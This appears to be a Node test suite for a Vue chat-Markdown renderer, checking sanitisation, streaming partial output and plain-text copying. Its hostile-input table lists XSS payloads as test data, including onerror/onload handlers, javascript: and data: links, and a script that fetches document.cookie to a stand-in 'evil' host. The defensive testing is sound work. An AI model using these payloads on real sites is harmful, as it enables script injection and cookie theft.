// AI 对话的 Markdown 渲染 (src/services/chatMarkdown.ts + components/ChatMarkdownBody.ts):
// 用 Vue 服务端渲染拿到真实输出, 断言结构、流式半截内容, 以及敌意输入里没有可执行内容。
// 每条安全用例同时断言「marked.parse 直接塞 v-html」会出问题, 证明检查本身抓得到。
import test from 'node:test'
import assert from 'node:assert/strict'
import { createSSRApp, h } from 'vue'
import { renderToString } from 'vue/server-renderer'
import { marked } from 'marked'
import ChatMarkdownBody from '../src/components/ChatMarkdownBody.ts'
import { chatMarkdownSource, chatPlainText, safeHref, safeImageHref } from '../src/services/chatMarkdown.ts'

const render = async (text, streaming = false) =>
  (await renderToString(createSSRApp({ render: () => h(ChatMarkdownBody, { text, streaming }) }))).replace(/<!--[\s\S]*?-->/g, '')
const naive = text => marked.parse(text, { gfm: true, breaks: true, async: false })

// 输出里允许出现的标签与属性 (渲染函数只会生成这些)
const TAGS = new Set(['div', 'p', 'span', 'strong', 'em', 'del', 'code', 'pre', 'br', 'a', 'ul', 'ol', 'li', 'input', 'blockquote', 'hr',
  'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'table', 'thead', 'tbody', 'tr', 'th', 'td', 'button', 'svg', 'path'])
const ATTRS = new Set(['class', 'href', 'target', 'rel', 'title', 'aria-label', 'aria-hidden', 'type', 'checked', 'disabled', 'start', 'tabindex',
  'style', 'viewbox', 'width', 'height', 'fill', 'stroke', 'stroke-width', 'stroke-linejoin', 'd'])

/** 找出 HTML 里的可执行 / 越界内容: 不在白名单的标签与属性、on* 事件、非 http(s)/mailto 链接、带 url( 的样式 */
function executable(html) {
  const found = []
  for (const [, tag, attrs] of html.matchAll(/<([a-zA-Z][\w:-]*)([^>]*)>/g)) {
    const name = tag.toLowerCase()
    if (!TAGS.has(name)) found.push(`<${name}>`)
    for (const [, attr, , , v1, v2, v3] of attrs.matchAll(/([^\s"'=<>/]+)(\s*=\s*("([^"]*)"|'([^']*)'|([^\s>]+)))?/g)) {
      const a = attr.toLowerCase()
      const value = (v1 ?? v2 ?? v3 ?? '').replace(/&amp;/g, '&')
      if (a.startsWith('on')) found.push(`${name}[${a}]`)
      else if (!ATTRS.has(a)) found.push(`${name}[${a}]`)
      else if ((a === 'href' || a === 'src') && !/^(https?:|mailto:)/i.test(value)) found.push(`${name}[${a}=${value}]`)
      else if (a === 'style' && /url\(|expression|javascript:/i.test(value)) found.push(`${name}[style]`)
    }
  }
  return found
}

const HOSTILE = {
  'script tag': '前文 <script>alert(1)</script> 后文',
  'block script': '<script>\nfetch("//evil/"+document.cookie)\n</script>',
  'img onerror': '看图 <img src=x onerror="alert(1)">',
  'svg onload': '<svg onload=alert(1)><circle r=1></svg>',
  'iframe srcdoc': '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  'raw anchor javascript:': '<a href="javascript:alert(1)">点我</a>',
  'anchor with onclick': '<a href="https://ok.example" onclick="alert(1)">ok</a>',
  'style tag': '<style>body{display:none}</style>正文',
  'markdown javascript: link': '[点我](javascript:alert(1))',
  'mixed-case javascript: link': '[点我](JaVaScRiPt:alert(1))',
  'entity-obfuscated javascript: link': '[点我](jav&#x61;script:alert(1))',
  'data: link': '[点我](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
  'autolink javascript:': '<javascript:alert(1)>',
  'reference link javascript:': '[点我][x]\n\n[x]: javascript:alert(1)',
  'image javascript:': '![a](javascript:alert(1))',
  'image data:': '![a](data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)',
  'remote image (tracking pixel)': '![a](https://evil.example/p.png?q=book-text)',
  'html in list and quote': '- <img src=x onerror=alert(1)>\n> <script>alert(1)</script>',
  'html in table cell': '| a | b |\n|---|---|\n| <img src=x onerror=alert(1)> | <b onmouseover=alert(1)>x</b> |',
  'malformed nesting': '<div><p onclick="alert(1)">x<<script>script>alert(1)<</script>/script>',
  'form and input': '<form action="https://evil"><input name=q autofocus onfocus=alert(1)></form>',
  'object / embed': '<object data="javascript:alert(1)"></object><embed src="javascript:alert(1)">',
  'meta refresh': '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
}

for (const [name, input] of Object.entries(HOSTILE)) {
  test(`hostile input renders without executable content: ${name}`, async () => {
    assert.ok(executable(naive(input)).length > 0, 'marked.parse + v-html 会放进可执行内容 (检查有效)')
    for (const streaming of [false, true]) {
      const html = await render(input, streaming)
      assert.deepEqual(executable(html), [], html)
    }
  })
}

test('raw HTML stays visible as text instead of disappearing', async () => {
  const html = await render('前文 <script>alert(1)</script> 后文')
  assert.match(html, /&lt;script&gt;alert\(1\)&lt;\/script&gt;/)
  assert.match(html, /前文/)
  assert.match(html, /后文/)
})

test('HTML inside code is shown literally (naive marked escapes it too; guards regressions)', async () => {
  const html = await render('```html\n<script>alert(1)</script>\n<img src=x onerror=alert(1)>\n```\n\n行内 `<b onclick=x>`')
  assert.deepEqual(executable(html), [])
  assert.match(html, /<pre[^>]*><code>&lt;script&gt;alert\(1\)&lt;\/script&gt;/)
  assert.match(html, /<code>&lt;b onclick=x&gt;<\/code>/)
})

test('images are never loaded: https images become a link, others plain text', async () => {
  const html = await render('![封面](https://example.com/a.png) ![坏](http://example.com/b.png)')
  assert.doesNotMatch(html, /<img/)
  assert.match(html, /<a href="https:\/\/example.com\/a.png" class="chat-md-img"[^>]*>/)
  assert.doesNotMatch(html, /href="http:\/\/example.com\/b.png"/)
})

test('safe links keep http / https / mailto and open outside the app', async () => {
  const html = await render('[官网](https://code.jiangshu.ai/LightRead/) [旧站](http://example.com) [写信](mailto:a@example.com) https://auto.example/x')
  for (const href of ['https://code.jiangshu.ai/LightRead/', 'http://example.com/', 'mailto:a@example.com', 'https://auto.example/x']) {
    assert.match(html, new RegExp(`<a href="${href.replace(/[.?/]/g, '\\$&')}" target="_blank" rel="noopener noreferrer nofollow"`))
  }
  assert.equal(safeHref('/relative'), null)
  assert.equal(safeHref('  javascript:alert(1)'), null)
  assert.equal(safeHref('java\tscript:alert(1)'), null)
  assert.equal(safeHref('vbscript:x'), null)
  assert.equal(safeImageHref('http://a.example/x.png'), null)
})

test('common chat Markdown renders to the expected elements', async () => {
  const html = await render([
    '## 人物关系', '', '**苏格拉底**是*主角*，~~不是~~配角。', '第二行紧跟', '',
    '1. 第一点', '   - 子项 A', '   - 子项 B', '2. 第二点', '',
    '- [x] 读完第一卷', '- [ ] 读第二卷', '',
    '> 认识你自己', '', '---', '',
    '| 人物 | 立场 |', '|:--|--:|', '| 色拉叙马霍斯 | 强者的利益 |', '',
    '```python', 'print("正义")', '```',
  ].join('\n'))
  assert.match(html, /<h2>人物关系<\/h2>/)
  assert.match(html, /<strong>苏格拉底<\/strong>是<em>主角<\/em>，<del>不是<\/del>配角。<br>第二行紧跟/)
  assert.match(html, /<ol><li>第一点<ul><li>子项 A<\/li><li>子项 B<\/li><\/ul><\/li><li>第二点<\/li><\/ol>/)
  assert.match(html, /<li class="chat-md-task"><input type="checkbox" checked disabled aria-label="[^"]+"><span>读完第一卷<\/span><\/li>/)
  assert.match(html, /<input type="checkbox" disabled aria-label="[^"]+"><span>读第二卷/)
  assert.match(html, /<blockquote><p>认识你自己<\/p><\/blockquote>/)
  assert.match(html, /<hr>/)
  assert.match(html, /<div class="chat-md-table" tabindex="0"><table><thead><tr><th style="text-align:left;">人物<\/th><th style="text-align:right;">立场<\/th>/)
  assert.match(html, /<td style="text-align:left;">色拉叙马霍斯<\/td>/)
  assert.match(html, /<div class="chat-md-code"><div class="chat-md-code-head"><span>python<\/span><button type="button" class="chat-md-copy"/)
  assert.match(html, /<pre tabindex="0"><code>print\(&quot;正义&quot;\)<\/code><\/pre>/)
})

test('entities in model text show as characters', async () => {
  const html = await render('A &amp; B &lt;tag&gt; &#x4e2d;')
  assert.match(html, /<p>A &amp; B &lt;tag&gt; 中<\/p>/)
})

test('thinking blocks are hidden, also while the block is still open', () => {
  assert.equal(chatMarkdownSource('<think>想一想</think>\n答案'), '答案')
  assert.equal(chatMarkdownSource('</think>答案'), '答案')
  assert.equal(chatMarkdownSource('答案前<think>还在想', true), '答案前')
  assert.equal(chatMarkdownSource('答案<thi', true), '答案')
})

test('streaming: half-finished constructs render without flicker', async () => {
  // 没闭合的代码块: 已到的代码照常显示成代码
  assert.match(await render('看代码:\n```js\nlet a = 1', true), /<pre tabindex="0"><code>let a = 1<\/code><\/pre>/)
  // 表格只到表头: 先不显示那一行, 等分隔行来了再整表出现
  const header = await render('对比如下:\n\n| 人物 | 立场 |', true)
  assert.doesNotMatch(header, /\| 人物/)
  assert.match(await render('对比如下:\n\n| 人物 | 立场 |\n|---|---|\n| 甲', true), /<table>/)
  // 刚打开的 ** 不露出星号; 写了字的先当加粗显示
  assert.equal(chatMarkdownSource('结论是**', true), '结论是')
  assert.equal(chatMarkdownSource('结论是*', true), '结论是')
  assert.match(await render('结论是**正义', true), /<strong>正义<\/strong>/)
  assert.match(await render('用 `print', true), /<code>print<\/code>/)
  assert.match(await render('这是*斜体*', true), /<em>斜体<\/em>/)
  // 只来了序号的列表项先不显示 (停止回答时也按这条处理)
  assert.equal(chatMarkdownSource('1. 第一点\n2.', true), '1. 第一点')
  assert.equal(chatMarkdownSource('- 甲\n- ', true), '- 甲')
  // 结束后按原文渲染 (不再补)
  assert.match(await render('结论是**正义'), /结论是\*\*正义/)
})

test('fuzz: random fragments of Markdown and HTML never throw or leak elements', async () => {
  const parts = ['**', '*', '`', '```', '~~', '|', '|---|', '\n', '\n\n', '- ', '1. ', '> ', '#', '[', ']', '(', ')', 'javascript:', 'https://a.b',
    '<', '>', '<img src=x onerror=alert(1)>', '<script>', '</script>', '![', '<think>', '</think>', '&#', '&amp;', '正义', 'text', '  ']
  let seed = 7
  const rand = n => (seed = (seed * 1103515245 + 12345) % 2147483648) % n
  for (let i = 0; i < 400; i++) {
    let s = ''
    for (let j = 0, n = 1 + rand(40); j < n; j++) s += parts[rand(parts.length)]
    for (const streaming of [false, true]) {
      const html = await render(s, streaming)
      assert.deepEqual(executable(html), [], JSON.stringify(s))
    }
  }
})

test('copying an answer gives plain text: no Markdown marks, lists and tables stay readable', () => {
  const answer = [
    '## 正义的三种说法', '',
    '**色拉叙马霍斯**认为正义是*强者的利益*，~~并非~~如此。', '',
    '1. 克法洛斯：说真话',
    '2. 玻勒马霍斯：助友损敌',
    '   - 苏格拉底的反驳',
    '', '| 人物 | 主张 |', '|:--|:--|', '| 克法洛斯 | 还债 |', '',
    '> 正义是灵魂的德性。', '',
    '```python', 'def is_just(x):', '    return x', '```', '',
    '- [x] 读完第一卷', '- [ ] 读第二卷', '',
    '参考：[理想国](https://zh.wikipedia.org/wiki/理想国)、<https://example.com>、[坏链接](javascript:alert(1))', '',
    'a &amp; b',
  ].join('\n')
  assert.equal(chatPlainText(answer), [
    '正义的三种说法', '',
    '色拉叙马霍斯认为正义是强者的利益，并非如此。', '',
    '1. 克法洛斯：说真话',
    '2. 玻勒马霍斯：助友损敌',
    '  • 苏格拉底的反驳', '',
    '人物\t主张', '克法洛斯\t还债', '',
    '正义是灵魂的德性。', '',
    'def is_just(x):', '    return x', '',
    '• ☑ 读完第一卷', '• ☐ 读第二卷', '',
    '参考：理想国 (https://zh.wikipedia.org/wiki/理想国)、https://example.com、坏链接', '',
    'a & b',
  ].join('\n'))
  // 思考块与渲染时一样去掉; 纯文字原样
  assert.equal(chatPlainText('<think>想一想</think>\n\n答案是**四十二**'), '答案是四十二')
  assert.equal(chatPlainText('没有任何记号'), '没有任何记号')
  assert.equal(chatPlainText(''), '')
})
